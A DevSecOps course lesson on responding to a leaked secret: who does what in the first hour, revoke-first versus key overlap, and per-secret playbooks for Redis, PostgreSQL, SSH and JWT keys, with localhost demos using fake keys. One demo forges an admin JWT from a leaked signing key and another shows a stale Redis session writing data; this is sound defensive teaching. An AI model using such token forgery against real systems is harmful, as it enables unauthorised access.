<p class="lead">The last three lessons were about blocking and detecting. This one answers the harder question: the key is <strong>already</strong> out, so who does what in the first hour? You will be able to choose the replacement order for each kind of secret, read logs to find out whether the key was used, explain why rewriting Git history is not enough, and turn the incident into a new blocking rule.</p>

<h3>What you already know, and where this lesson goes further</h3>
<div class="callout ok"><p>↪ Covered in <a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>, <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy VPS 4.5</a> and <a href="/courses/authentication/learn?lessonSlug=auth-11-2-xoay-khoa">Authentication 11.2</a>: a pushed secret is a leaked secret, rotate first and only then clean history with <code>git filter-repo</code>; during a <em>scheduled</em> rotation you may keep the old key a while so users are not thrown out.</p></div>
<p>History-cleaning commands are not repeated here. We do the missing part: a <strong>playbook per kind of secret</strong>, who does what in the first hour, and where the "scheduled rotation" habit becomes <strong>wrong</strong> once a key has leaked.</p>
<p>Picture this: you accidentally post a photo of your room key to the class group. Deleting the post is a good idea, but anyone who saved it can still cut a copy. What works is <strong>changing the lock</strong>. Only then do you ask: between the post and the new lock, did anyone get in?</p>
<div class="kv-grid"><div class="kv"><span class="k">Revoke</span><span class="v">Make the old key invalid where it was issued. This is changing the lock.</span></div><div class="kv"><span class="k">Rotate</span><span class="v">Issue a new key, move the application to it, revoke the old one.</span></div><div class="kv"><span class="k">Exposure window</span><span class="v">From the moment the key got out to the moment it was revoked. Not from when you noticed.</span></div><div class="kv"><span class="k">Blast radius</span><span class="v">What a holder of that key can do.</span></div></div>

<h3>Six jobs in order, and who does them in the first hour</h3>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Job 1</span><span class="lz-t">Report</span><span class="lz-d">Tell the secret's owner now, with the place and the time. Never paste the value.</span></div><div class="lz-step"><span class="lz-k">Job 2</span><span class="lz-t">Revoke / rotate</span><span class="lz-d">Remove the old key's power, including open sessions.</span></div><div class="lz-step"><span class="lz-k">Job 3</span><span class="lz-t">Verify</span><span class="lz-d">The old key is refused, the app runs on the new one.</span></div><div class="lz-step"><span class="lz-k">Job 4</span><span class="lz-t">Read logs</span><span class="lz-d">Within the exposure window, who used it and for what.</span></div><div class="lz-step"><span class="lz-k">Job 5</span><span class="lz-t">Clean copies</span><span class="lz-d">Code, Git history, logs, chat, Docker images.</span></div><div class="lz-step"><span class="lz-k">Job 6</span><span class="lz-t">Prevent a repeat</span><span class="lz-d">A new rule with test cases, and an updated secret register.</span></div></div>
<p>The sections <strong>Demo 1…5</strong> below are numbered in the order you run them, not by job; each heading says which of the six jobs it belongs to.</p>
<p>One person may hold several roles, but each job needs exactly one owner:</p>
<table><thead><tr><th>Role</th><th>First-hour work</th><th>Does an intern do it?</th></tr></thead><tbody>
<tr><td>Finder</td><td>Report at once, keep the evidence (link, commit id, time)</td><td>Yes. This is often you.</td></tr>
<tr><td>Secret owner</td><td>Revoke, reissue, decide whether downtime is acceptable</td><td>Only when clearly assigned</td></tr>
<tr><td>Incident lead</td><td>Split the work, decide the order, inform managers and the client</td><td>No</td></tr>
<tr><td>Scribe</td><td>Write the timeline: who did what, who saw what</td><td>Can do it, and it is a great way to learn</td></tr>
</tbody></table>
<p>The report should let the reader act without asking you anything back:</p>
<pre><code class="language-text">[LỘ BÍ MẬT] STORAGE_KEY (kho tệp LabFlow)
Ở đâu : commit 4f2c9e1, tệp backup.sh, đã push lên origin/main
Lúc   : đẩy khoảng 10:00, tôi thấy lúc 11:08 (giờ VN, tức 03:00Z và 04:08Z)
Ai xem được: mọi người có quyền đọc repo, job CI
Tôi đã làm: chưa đổi gì
Cần: chủ khoá thu hồi. Không dán giá trị khoá vào kênh này.</code></pre>
<p>The template is in Vietnamese; line by line it says: what leaked, where, when it was pushed and noticed, who can see it, what I have done so far (nothing), and what I need (the owner revokes; no key value in this channel). The commit id and times are examples. <code>Z</code> means UTC; Vietnam time is UTC+7, so 10:00 in Vietnam = 03:00Z. If you caused the leak, say so. Hiding it for an hour adds an hour to the exposure window.</p>

<h3>Setting up the exercises</h3>
<p>You need Node 22 or later, git, gitleaks 8.30.1, shellcheck (these four were installed in <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">lab 0.1</a>). You also need <code>redis-server</code> 6 or later (the authoring machine uses 8.2.2); lab 0.1 does <strong>not</strong> install Redis, so use the commands just below. Create a <code>dso25/</code> folder, copy the files below into it, install the YAML library, and run commands <strong>from the parent folder</strong>:</p>
<pre><code class="language-bash"><span class="tok-comment"># macOS</span>
brew install redis
<span class="tok-comment"># Ubuntu or WSL</span>
sudo apt update &amp;&amp; sudo apt install redis-server
<span class="tok-comment"># check: it must print version v=6 or later</span>
redis-server --version</code></pre>
<pre><code class="language-bash">mkdir -p dso25 tmp/dso25
npm install js-yaml@4</code></pre>
<p>The authoring machine is macOS arm64 with Node 26.8.1. On Windows use WSL. Every key is <strong>fake</strong> and generated at run time. Servers listen only on <code>127.0.0.1</code> (ports 20360, 20361, 20370). Program output is in Vietnamese; each block is explained below it.</p>
<p>📄 <code>dso25/nha-cung-cap.mjs</code> — a home-made "file storage provider". It issues keys, revokes them and writes a log. It is a <strong>simulation</strong>, not R2, S3 or any real service.</p>
<pre><code class="language-javascript">// A HOME-MADE "file storage provider": issues keys, revokes keys, writes an access log.
import http from 'node:http';
import crypto from 'node:crypto';

export const fingerprint = (s) =&gt; crypto.createHash('sha256').update(s).digest('hex').slice(0, 12);

export async function startProvider(port) {
  const keys = new Map(); // key -&gt; { id, active }
  const log = [];
  let clock = Date.parse('2026-12-07T08:00:00Z'); // fake clock: reruns give the same result
  const server = http.createServer((req, res) =&gt; {
    const found = keys.get(req.headers['x-api-key']);
    const status = found?.active ? 200 : 401;
    log.push({
      time: new Date(clock).toISOString(),
      keyId: found?.id ?? '-', // the log records the key ID, never the value
      ip: req.headers['x-demo-ip'] ?? req.socket.remoteAddress,
      agent: req.headers['user-agent'],
      method: req.method,
      path: req.url,
      status,
    });
    res.statusCode = status;
    res.setHeader('connection', 'close'); // one fresh connection per call
    res.end();
  });
  await new Promise((ok) =&gt; server.listen(port, '127.0.0.1', ok));
  return {
    log,
    createKey(id) {
      const value = &#96;lfst_&#36;{crypto.randomBytes(18).toString('hex')}&#96;;
      keys.set(value, { id, active: true });
      return value;
    },
    revoke(value) { keys.get(value).active = false; },
    at(hhmm) { clock = Date.parse(&#96;2026-12-07T&#36;{hhmm}:00Z&#96;); },
    async call(key, { method = 'GET', path = '/files', ip = '203.0.113.10', agent = 'labflow-api/1.0' } = {}) {
      const r = await fetch(&#96;http://127.0.0.1:&#36;{port}&#36;{path}&#96;, {
        method,
        headers: { 'x-api-key': key, 'x-demo-ip': ip, 'user-agent': agent },
      });
      return r.status;
    },
    close() { server.closeAllConnections(); server.close(); },
  };
}</code></pre>

<h3>Demo 1 (job 2): revoke first, or overlap two keys?</h3>
<p>📄 <code>dso25/01-thu-tu.mjs</code> — the same leak, two orders. After each step the app and a stranger each make one call.</p>
<pre><code class="language-javascript">// Two replacement orders, tried on the same home-made provider.
import { startProvider } from './nha-cung-cap.mjs';

async function scenario(title, steps) {
  const p = await startProvider(20360);
  try {
    const world = { p, oldKey: p.createKey('key-A'), newKey: null };
    world.appKey = world.oldKey;
    console.log(&#96;&#92;n&#36;{title}&#96;);
    console.log('bước'.padEnd(34) + 'app'.padEnd(8) + 'kẻ lạ (cầm khoá cũ)');
    for (const [label, action] of [['(vừa phát hiện lộ)', () =&gt; {}], ...steps]) {
      action(world);
      const app = await p.call(world.appKey);
      const thief = await p.call(world.oldKey, { ip: '198.51.100.77', agent: 'curl/8.7.1' });
      console.log(label.padEnd(34) + String(app).padEnd(8) + thief);
    }
  } finally {
    p.close();
  }
}

const create = (w) =&gt; { w.newKey = w.p.createKey('key-B'); };
const deploy = (w) =&gt; { w.appKey = w.newKey; };
const revoke = (w) =&gt; { w.p.revoke(w.oldKey); };

await scenario('A. THU HỒI TRƯỚC (chặn ngay, app đứt một lúc)', [
  ['1. thu hồi khoá cũ', revoke],
  ['2. cấp khoá mới', create],
  ['3. đưa khoá mới vào app', deploy],
]);
await scenario('B. CHỒNG KHOÁ (app không đứt, kẻ lạ còn cửa)', [
  ['1. cấp khoá mới', create],
  ['2. đưa khoá mới vào app', deploy],
  ['3. thu hồi khoá cũ', revoke],
]);</code></pre>
<pre><code class="language-bash">node dso25/01-thu-tu.mjs</code></pre>
<div class="out">A. THU HỒI TRƯỚC (chặn ngay, app đứt một lúc)
bước                              app     kẻ lạ (cầm khoá cũ)
(vừa phát hiện lộ)                200     200
1. thu hồi khoá cũ                401     401
2. cấp khoá mới                   401     401
3. đưa khoá mới vào app           200     401

B. CHỒNG KHOÁ (app không đứt, kẻ lạ còn cửa)
bước                              app     kẻ lạ (cầm khoá cũ)
(vừa phát hiện lộ)                200     200
1. cấp khoá mới                   200     200
2. đưa khoá mới vào app           200     200
3. thu hồi khoá cũ                200     401</div>
<p>The columns are: step, app status, stranger status (holding the old key). Order A (revoke first) stops the stranger at step 1, at the price of <code>401</code> for the app until the new key arrives. Order B (overlap) never breaks the app, but the stranger keeps getting <code>200</code> for two steps. Neither is right everywhere. The question to ask: <strong>what do we lose if the key lives ten more minutes, compared with ten minutes of downtime?</strong></p>
<table><thead><tr><th>Situation</th><th>Choose</th><th>Why</th></tr></thead><tbody>
<tr><td>Key leaked publicly and can write or delete data, or spend money</td><td>Revoke first</td><td>Downtime is repairable; deleted or stolen data is hard to repair</td></tr>
<tr><td>Provider allows two keys, you can switch within minutes while watching the log live</td><td>Overlap, with no pause</td><td>No downtime, and the extra window is short and watched</td></tr>
<tr><td>Revoking first would lock you out (your only SSH key)</td><td>Add the new key, test login, then remove the old one</td><td>Losing the way into the server blocks everything that follows</td></tr>
</tbody></table>

<h3>A playbook per kind of secret</h3>
<p>"Change the password" is not one operation. Prepare four answers for each kind: where to revoke, who uses it, what else to cut, which log to read.</p>
<table><thead><tr><th>Secret</th><th>Revoke where</th><th>Extra step (often forgotten)</th></tr></thead><tbody>
<tr><td>Third-party API or storage key</td><td>The provider's key management page</td><td>Check for strange files, bills and resources made with it</td></tr>
<tr><td>Database password</td><td><code>ALTER ROLE</code> (PostgreSQL)</td><td>Cut open sessions; look for strange roles, tables, functions</td></tr>
<tr><td>Redis password</td><td><code>ACL SETUSER</code> or <code>requirepass</code></td><td>Remove the old password and <strong>persist</strong> the change (see Demo 2); cut open sessions; treat login session data as read</td></tr>
<tr><td>Token signing key (<code>JWT_SECRET</code>)</td><td>The backend's key ring</td><td>Drop the old key completely; everyone logs in again; revoke refresh tokens too</td></tr>
<tr><td>SSH deploy key</td><td><code>authorized_keys</code> on the server</td><td>Record evidence, then <strong>cut open sessions</strong> (see below the table); look for strange keys, cron jobs and services left behind</td></tr>
<tr><td>GitHub personal access token (PAT), registry token</td><td>Developer settings of the issuing account</td><td>Review commits, packages and images pushed with it</td></tr>
<tr><td>A job's <code>GITHUB_TOKEN</code></td><td>Expires when the job finishes (per GitHub docs)</td><td>If the job is still running, cancel it; still check what it did</td></tr>
<tr><td>Webhook secret</td><td>Change it on both the sender and the receiver</td><td>Review events received in the window: some may be forged</td></tr>
</tbody></table>
<h4>SSH key: removing the <code>authorized_keys</code> line throws nobody out</h4>
<p><code>sshd</code> reads <code>authorized_keys</code> only at login. A session already open survives the removal, just like the Redis session in Demo 2. Order: add the new key and pass its test → remove the old key's line (so nobody can come back) → record evidence → cut sessions → check. Work from an <strong>administrator account other than <code>deploy</code></strong>, and keep that session open throughout.</p>
<pre><code class="language-bash"><span class="tok-comment"># 1) record evidence BEFORE cutting: who is on, from which address, the sshd log</span>
who
sudo ss -tnp | grep sshd
sudo journalctl -u ssh -u sshd --since "2 days ago" &gt; sshd-evidence.log
<span class="tok-comment"># 2) identify YOUR OWN session so you keep it</span>
echo "$SSH_CONNECTION"; tty; whoami
<span class="tok-comment"># 3) list sshd processes running as user deploy, read them carefully</span>
pgrep -u deploy -af sshd
<span class="tok-comment"># 4) cut those sessions</span>
sudo pkill -u deploy sshd
<span class="tok-comment"># 5) check: what is still running as user deploy?</span>
pgrep -u deploy -af .</code></pre>
<div class="callout danger"><p><strong>Not run in this lesson (no Linux server to try on):</strong> the commands above are written for Linux with OpenSSH. Read the <code>pgrep</code> list before running <code>pkill</code>. If you are logged in as <code>deploy</code> yourself, this cuts you too: log in with another admin account first, or only <code>sudo kill PID</code> the sessions that are not yours. Log and process names differ between distributions. <strong>Done when:</strong> <code>pgrep -u deploy -af sshd</code> prints nothing, a login with the old key is refused, and your admin session is still alive. The stranger may have left background processes: the last command lists everything still running as <code>deploy</code> for you to review.</p></div>
<p>A <strong>webhook</strong> is an HTTP call another service sends you when something happens. The webhook secret is how you check that the call really came from them.</p>

<h3>Demo 2 (job 2): changing the password does not throw out whoever is inside</h3>
<p>Many people think changing the password ends it. On long-lived connections, authentication happens <strong>once, at login</strong>. Like a guard who only checks badges at the door: a new badge design does not remove people already inside. We try it on a real, temporary Redis.</p>
<p>📄 <code>dso25/02-phien-cu.mjs</code></p>
<pre><code class="language-javascript">// A REAL Redis, temporary, on 127.0.0.1: does a password change kick out open sessions?
import net from 'node:net';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';

const PORT = 20370;
const pw = () =&gt; crypto.randomBytes(16).toString('hex');
const adminPw = pw(), oldPw = pw(), newPw = pw();

// The admin password goes through stdin, not the command line
const server = spawn('redis-server', ['-'], { stdio: ['pipe', 'ignore', 'ignore'] });
server.stdin.end(&#96;port &#36;{PORT}&#92;nbind 127.0.0.1&#92;nsave ""&#92;nappendonly no&#92;nrequirepass &#36;{adminPw}&#92;n&#96;);

// Minimal client: keeps ONE connection, sends inline commands, reads the reply line
async function connect() {
  for (let i = 0; i &lt; 50; i++) {
    const sock = net.connect(PORT, '127.0.0.1');
    const ok = await new Promise((r) =&gt; sock.once('connect', () =&gt; r(true)).once('error', () =&gt; r(false)));
    if (!ok) { await new Promise((r) =&gt; setTimeout(r, 100)); continue; }
    sock.on('error', () =&gt; {});
    return {
      send(line) {
        if (sock.destroyed || sock.readableEnded) return Promise.resolve('(kết nối đã bị đóng)');
        return new Promise((resolve) =&gt; {
          const done = (v) =&gt; { sock.off('data', onData).off('close', onClose); resolve(v); };
          const onData = (d) =&gt; done(String(d).trim().split('&#92;r&#92;n')[0]);
          const onClose = () =&gt; done('(kết nối đã bị đóng)');
          sock.on('data', onData).on('close', onClose);
          sock.write(&#96;&#36;{line}&#92;r&#92;n&#96;);
        });
      },
      close: () =&gt; sock.destroy(),
    };
  }
  throw new Error('redis-server không lên');
}
const login = async (password) =&gt; {
  const c = await connect();
  const reply = await c.send(&#96;AUTH app &#36;{password}&#96;);
  c.close();
  return reply.startsWith('+OK') ? 'vào được' : 'bị từ chối (WRONGPASS)';
};

const opened = [];
try {
  const admin = await connect(); opened.push(admin);
  await admin.send(&#96;AUTH &#36;{adminPw}&#96;);
  await admin.send(&#96;ACL SETUSER app on &gt;&#36;{oldPw} ~* +@all&#96;);

  const thief = await connect(); opened.push(thief);
  await thief.send(&#96;AUTH app &#36;{oldPw}&#96;); // the stranger logged in earlier
  console.log(&#96;0. phiên của kẻ lạ, PING        : &#36;{await thief.send('PING')}&#96;);

  await admin.send(&#96;ACL SETUSER app &lt;&#36;{oldPw} &gt;&#36;{newPw}&#96;);
  console.log('1. đã đổi mật khẩu (gỡ cũ, thêm mới)');
  console.log(&#96;   đăng nhập MỚI bằng mk cũ     : &#36;{await login(oldPw)}&#96;);
  console.log(&#96;   phiên CŨ ghi dữ liệu         : &#36;{await thief.send('SET hacked yes')}&#96;);

  const killed = await admin.send('CLIENT KILL USER app');
  console.log(&#96;2. CLIENT KILL USER app         : cắt &#36;{killed.slice(1)} phiên&#96;);
  console.log(&#96;   phiên CŨ ghi tiếp            : &#36;{await thief.send('SET hacked again')}&#96;);
  console.log(&#96;   ứng dụng dùng mật khẩu mới   : &#36;{await login(newPw)}&#96;);
  console.log(&#96;   dữ liệu kẻ lạ ghi vẫn còn    : GET hacked → &#36;{(await admin.send('GET hacked')) === '$3' ? 'còn (3 byte)' : 'không'}&#96;);
} finally {
  opened.forEach((c) =&gt; c.close());
  server.kill('SIGTERM');
}</code></pre>
<pre><code class="language-bash">node dso25/02-phien-cu.mjs</code></pre>
<div class="out">0. phiên của kẻ lạ, PING        : +PONG
1. đã đổi mật khẩu (gỡ cũ, thêm mới)
   đăng nhập MỚI bằng mk cũ     : bị từ chối (WRONGPASS)
   phiên CŨ ghi dữ liệu         : +OK
2. CLIENT KILL USER app         : cắt 1 phiên
   phiên CŨ ghi tiếp            : (kết nối đã bị đóng)
   ứng dụng dùng mật khẩu mới   : vào được
   dữ liệu kẻ lạ ghi vẫn còn    : GET hacked → còn (3 byte)</div>
<p>Two lessons. One: after the change a new login is refused, yet the old session <strong>can still write</strong> until <code>CLIENT KILL USER app</code> cuts it (the line after that says the connection is closed). Two: cutting the session does not remove what the stranger wrote — the last line shows the value is still there. Revocation stops the next action, it does not undo past ones.</p>
<h4>Redis: remove the old password, then persist the change</h4>
<p>There are two traps. <strong>One:</strong> <code>&gt;new_password</code> only <em>adds</em> a password; a Redis user can have several, so the leaked one still logs in. Remove it with <code>&lt;old_password</code>, or use <code>resetpass</code> (drops every password) and set the new one. <strong>Two:</strong> <code>ACL SETUSER</code> and <code>CONFIG SET requirepass</code> change only what is <em>in memory</em>. After a restart Redis reads the old file again and the leaked password <strong>comes back to life</strong>. Like changing a lock while the building plan still lists the old one: at the next repair the old lock is fitted again.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Change in memory</span><span class="lz-d">Add the new, remove the old. Applies to the next login at once.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Cut sessions</span><span class="lz-d">CLIENT KILL USER for connections already open.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Persist</span><span class="lz-d">Write it where Redis reads at startup.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Check again</span><span class="lz-d">Restart when allowed and try the old password: it must be refused.</span></div></div>
<p>Type these inside <code>redis-cli</code>, logged in as an administrator; do not put a password on a shell command line. Pick <em>one</em> way to change and <em>one</em> way to persist:</p>
<pre><code class="language-text"><span class="tok-comment"># way 1: you know the old password, remove exactly it and add the new one</span>
ACL SETUSER app &lt;OLD_PASSWORD &gt;NEW_PASSWORD
<span class="tok-comment"># way 2: drop ALL passwords of the user, then set the new one</span>
ACL SETUSER app resetpass &gt;NEW_PASSWORD
<span class="tok-comment"># with requirepass (the default user): this replaces the password</span>
CONFIG SET requirepass NEW_PASSWORD

<span class="tok-comment"># persist, when using an aclfile</span>
ACL SAVE
<span class="tok-comment"># persist, when the settings live in redis.conf</span>
CONFIG REWRITE</code></pre>
<table><thead><tr><th>Where Redis takes the password from</th><th>Persist with</th></tr></thead><tbody>
<tr><td>A separate ACL file (the config has an <code>aclfile</code> line)</td><td><code>ACL SAVE</code>. <code>CONFIG REWRITE</code> does not write the ACL file.</td></tr>
<tr><td><code>redis.conf</code> (a <code>requirepass</code> or <code>user</code> line), no <code>aclfile</code></td><td><code>CONFIG REWRITE</code>, or edit the file yourself</td></tr>
<tr><td>A <code>--requirepass</code> flag in the start command or docker compose, an environment variable</td><td>Edit the compose or env file and recreate the container. With no config file, <code>CONFIG REWRITE</code> returns an error.</td></tr>
</tbody></table>
<div class="callout warn"><p><strong>Check again:</strong> after saving, open the file and see that it changed; when a restart is allowed, log in with the old password (you must get <code>WRONGPASS</code>) and with the new one (it must work). The author tried this on a temporary Redis 8.2.2: changed without saving, then restarted, and the old password worked again; after <code>ACL SAVE</code> or <code>CONFIG REWRITE</code> it did not. The docker compose case was not tried.</p></div>
<h4>PostgreSQL</h4>
<p>PostgreSQL needs the session cut too. <strong>Collect evidence first, then cut</strong>: the session list tells you which address the stranger came from, and that row disappears once you cut.</p>
<pre><code class="language-sql">-- in psql, as an administrator
-- 1) change the password without typing it in clear text in a statement
&#92;password app
-- 2) record who is connected with that role
SELECT pid, client_addr, backend_start, state, left(query, 80)
FROM pg_stat_activity WHERE usename = 'app';
-- 3) cut those sessions
SELECT pg_terminate_backend(pid)
FROM pg_stat_activity WHERE usename = 'app' AND pid <> pg_backend_pid();</code></pre>
<p><strong>Check <code>pg_hba.conf</code> first.</strong> This file decides whether each way in asks for a password; the <em>first</em> matching line is used. If the path you test is <code>trust</code> (common on local installs) the server does not ask, any password gets in, and the test "the old password fails" means nothing. If the network path itself is <code>trust</code>, changing the password stops nobody.</p>
<pre><code class="language-sql">-- as an administrator: where the file is and which method each line uses
SHOW hba_file;
SELECT line_number, type, database, user_name, address, auth_method
FROM pg_hba_file_rules ORDER BY line_number;</code></pre>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no temporary PostgreSQL cluster: initialising one failed there) — on your machine you should see:</strong> open a <code>psql</code> session as role <code>app</code> on a test database, run the three steps from an admin session, then type <code>SELECT 1;</code> in the old session. <strong>Done when:</strong> the old session reports that its connection was terminated and a new login with the old password fails <em>when tried through a path that checks passwords</em> (<code>scram-sha-256</code>), for example <code>psql -h 127.0.0.1 -U app -d DB_NAME -W</code> matching a <code>scram-sha-256</code> line. According to the PostgreSQL docs, calling <code>pg_terminate_backend</code> requires suitable rights (superuser, membership in the target role, or <code>pg_signal_backend</code>). The <code>ALTER ROLE</code> page recommends <code>&#92;password</code> because a clear-text password may remain in command history or the server log.</p></div>
<p>After the cut, <em>your own application</em> also loses its connection if it uses that role. The pool (a set of kept connections) must get the new password and restart. Better still: one role per service, so cutting one does not drag down another.</p>

<h3>Demo 3 (job 2): a leaked signing key gets no grace period</h3>
<p>A <strong>JWT</strong> is a token (a login pass) that the server signs with a key. Whoever holds the signing key can <em>make passes</em>, with any name and any rights. In a scheduled rotation the backend usually accepts both the new key (v2) and the old one (v1) for a while. <code>kid</code> is the key id written in the token header so the backend knows which key to look up.</p>
<p>📄 <code>dso25/03-khoa-ky.mjs</code></p>
<pre><code class="language-javascript">// Rotating a signing key: keep the old one a while on schedule, NOT after a leak.
import crypto from 'node:crypto';

const b64 = (o) =&gt; Buffer.from(JSON.stringify(o)).toString('base64url');
const hmac = (data, key) =&gt; crypto.createHmac('sha256', key).update(data).digest('base64url');

function sign(payload, kid, key) {
  const body = &#96;&#36;{b64({ alg: 'HS256', kid })}.&#36;{b64(payload)}&#96;;
  return &#96;&#36;{body}.&#36;{hmac(body, key)}&#96;;
}
function verify(token, ring) {
  const [h, p, sig] = token.split('.');
  const { kid } = JSON.parse(Buffer.from(h, 'base64url'));
  const key = ring.get(kid); // look up only in the server's own key ring
  if (!key) return &#96;401 (không còn khoá &#36;{kid})&#96;;
  const good = hmac(&#96;&#36;{h}.&#36;{p}&#96;, key);
  if (sig.length !== good.length || !crypto.timingSafeEqual(Buffer.from(sig), Buffer.from(good))) return '401 (sai chữ ký)';
  const claims = JSON.parse(Buffer.from(p, 'base64url'));
  return &#96;200 role=&#36;{claims.role}&#96;;
}

const v1 = crypto.randomBytes(32);
const v2 = crypto.randomBytes(32);

const userToken = sign({ sub: 'sv001', role: 'student' }, 'v1', v1);   // issued before the leak
const forged = sign({ sub: 'sv001', role: 'admin' }, 'v1', v1);        // signed by whoever holds v1

const rings = {
  'xoay định kỳ (nhận v2 và v1)': new Map([['v2', v2], ['v1', v1]]),
  'xoay vì LỘ (chỉ nhận v2)': new Map([['v2', v2]]),
};
for (const [name, ring] of Object.entries(rings)) {
  console.log(name);
  console.log(&#96;  token thật cấp trước đó : &#36;{verify(userToken, ring)}&#96;);
  console.log(&#96;  token giả ký bằng v1    : &#36;{verify(forged, ring)}&#96;);
  console.log(&#96;  token đăng nhập lại (v2): &#36;{verify(sign({ sub: 'sv001', role: 'student' }, 'v2', v2), ring)}&#96;);
}</code></pre>
<pre><code class="language-bash">node dso25/03-khoa-ky.mjs</code></pre>
<div class="out">xoay định kỳ (nhận v2 và v1)
  token thật cấp trước đó : 200 role=student
  token giả ký bằng v1    : 200 role=admin
  token đăng nhập lại (v2): 200 role=student
xoay vì LỘ (chỉ nhận v2)
  token thật cấp trước đó : 401 (không còn khoá v1)
  token giả ký bằng v1    : 401 (không còn khoá v1)
  token đăng nhập lại (v2): 200 role=student</div>
<p>Rows in each group: the real token issued earlier, the forged token signed with v1, a token from a fresh login (v2). The second row is the point: keeping v1 "to be gentle" means a forged <code>admin</code> token still gets <code>200</code>. After a leak, drop v1 at once and accept that everyone logs in again. Also, if the backend issues refresh tokens (long-lived passes used to get new ones), review and revoke them, because a forger may already have traded a fake token for a valid session.</p>
<div class="callout danger"><p><strong>Real incident — Storm-0558, 2023.</strong> According to <a href="https://www.microsoft.com/en-us/security/blog/2023/07/14/analysis-of-storm-0558-techniques-for-unauthorized-email-access/" target="_blank" rel="noopener">Microsoft's analysis of 14 July 2023</a>: an attacker group acquired a consumer Microsoft account (MSA) signing key and used it to forge tokens; a validation flaw made that key trusted for Azure AD tokens too. From 15 May 2023 they accessed email of about 25 organisations. On 16 June Microsoft was told by a customer about unusual data access. Microsoft invalidated all MSA signing keys that were valid at the time of the incident. <strong>Lesson:</strong> a leaked signing key must be destroyed; each key must be trusted only for its own scope; and you need logs good enough to notice the unusual.</p></div>

<h3>Demo 4 (jobs 2 and 3): give the app the new key without scattering more copies</h3>
<p>In a hurry people leak a second time: they paste the new key on a command line (it stays in shell history) or create <code>.env.bak</code> (one more copy). The script below reads the value from <strong>stdin</strong> (standard input), replaces exactly one line, keeps owner-only permissions, and prints only a <strong>fingerprint</strong> (the first characters of its SHA-256 hash).</p>
<p>📄 <code>dso25/doi-env.sh</code></p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Usage: ./doi-env.sh VAR_NAME path/to/.env     (new value is read from stdin)
set -euo pipefail
name=$1
file=$2
[[ $name =~ ^[A-Z][A-Z0-9_]*$ ]] || { echo "tên biến không hợp lệ" &gt;&amp;2; exit 2; }
IFS= read -rs value
[[ -n $value ]] || { echo "giá trị rỗng, không đổi gì" &gt;&amp;2; exit 2; }
grep -q "^&#36;{name}=" "$file" || { echo "không thấy &#36;{name} trong &#36;{file}" &gt;&amp;2; exit 3; }
umask 077                              # temp file readable by the owner only
tmp=$(mktemp "&#36;{file}.XXXXXX")
trap 'rm -f "$tmp"' EXIT
NAME=$name VALUE=$value awk '
  index($0, ENVIRON["NAME"] "=") == 1 { print ENVIRON["NAME"] "=" ENVIRON["VALUE"]; next }
  { print }' "$file" &gt; "$tmp"
mv "$tmp" "$file"                      # swap in one step, never a half-written file
fp=$(printf %s "$value" | openssl dgst -sha256 -r | cut -c1-12)
echo "đã đổi &#36;{name}; vân tay giá trị mới: &#36;{fp}"</code></pre>
<p>📄 <code>dso25/04-doi-env.sh</code> — tries it on a fake env file, including two cases that must be refused:</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Try doi-env.sh on a FAKE env file in a temp folder
set -euo pipefail
here=$(cd "$(dirname "$0")" &amp;&amp; pwd)
dir=tmp/dso25/env
rm -rf "$dir"; mkdir -p "$dir"
printf 'PORT=4000&#92;nSTORAGE_KEY=lfst_%s&#92;nSTORAGE_KEY_REGION=auto&#92;n' "$(openssl rand -hex 18)" &gt; "$dir/.env"
chmod 600 "$dir/.env"
new="lfst_$(openssl rand -hex 18)"     # in real life: pasted from the provider
printf '%s&#92;n' "$new" | "$here/doi-env.sh" STORAGE_KEY "$dir/.env"
printf '%s&#92;n' "$new" | "$here/doi-env.sh" NO_SUCH_KEY "$dir/.env" || echo "mã thoát $?"
printf '&#92;n' | "$here/doi-env.sh" STORAGE_KEY "$dir/.env" || echo "mã thoát $?"
sed 's/lfst_.*/lfst_****/' "$dir/.env"
# shellcheck disable=SC2012
ls -l "$dir/.env" | cut -c1-10
echo "tệp tạm còn sót: $(find "$dir" -name '.env.*' | wc -l | tr -d ' ')"
rm -rf "$dir"</code></pre>
<pre><code class="language-bash">chmod +x dso25/doi-env.sh dso25/04-doi-env.sh
shellcheck dso25/doi-env.sh dso25/04-doi-env.sh && ./dso25/04-doi-env.sh</code></pre>
<div class="out">đã đổi STORAGE_KEY; vân tay giá trị mới: f79de660fbcf
không thấy NO_SUCH_KEY trong tmp/dso25/env/.env
mã thoát 3
giá trị rỗng, không đổi gì
mã thoát 2
PORT=4000
STORAGE_KEY=lfst_****
STORAGE_KEY_REGION=auto
-rw-------
tệp tạm còn sót: 0</div>
<p>In order: the key was changed; an unknown variable is refused with exit code 3; an empty value with exit code 2; then the file (masked), its permissions, and zero leftover temporary files.</p>
<p><strong>For real use</strong>, run the script <em>without a pipe</em>, from the folder holding the <code>.env</code> you want to change (adjust both paths to your machine):</p>
<pre><code class="language-bash">./dso25/doi-env.sh STORAGE_KEY .env</code></pre>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Run the command</span><span class="lz-d">The cursor just waits, with no prompt. That is normal.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Paste the new key</span><span class="lz-d">Nothing shows on screen (<code>read -s</code>). Do not paste twice.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Press Enter</span><span class="lz-d">The script prints a fingerprint; compare it with the one you expect.</span></div></div>
<div class="callout danger"><p><strong>Never use <code>echo</code> or <code>printf</code> with a real value.</strong> Typing <code>echo REAL_KEY | ./dso25/doi-env.sh …</code> puts the new key straight into shell history: a second leak. <code>04-doi-env.sh</code> uses <code>printf</code> only because its key is fake, generated into a script variable so the test needs nobody typing. If you did type a real key into a command, treat it as leaked and issue another.</p></div>
<p>Use fingerprints only for <em>long random</em> keys: a short human password can be guessed back from its hash. On a Docker Compose server the container must be <strong>recreated</strong> to receive the new variable:</p>
<pre><code class="language-bash">docker compose up -d --force-recreate backend
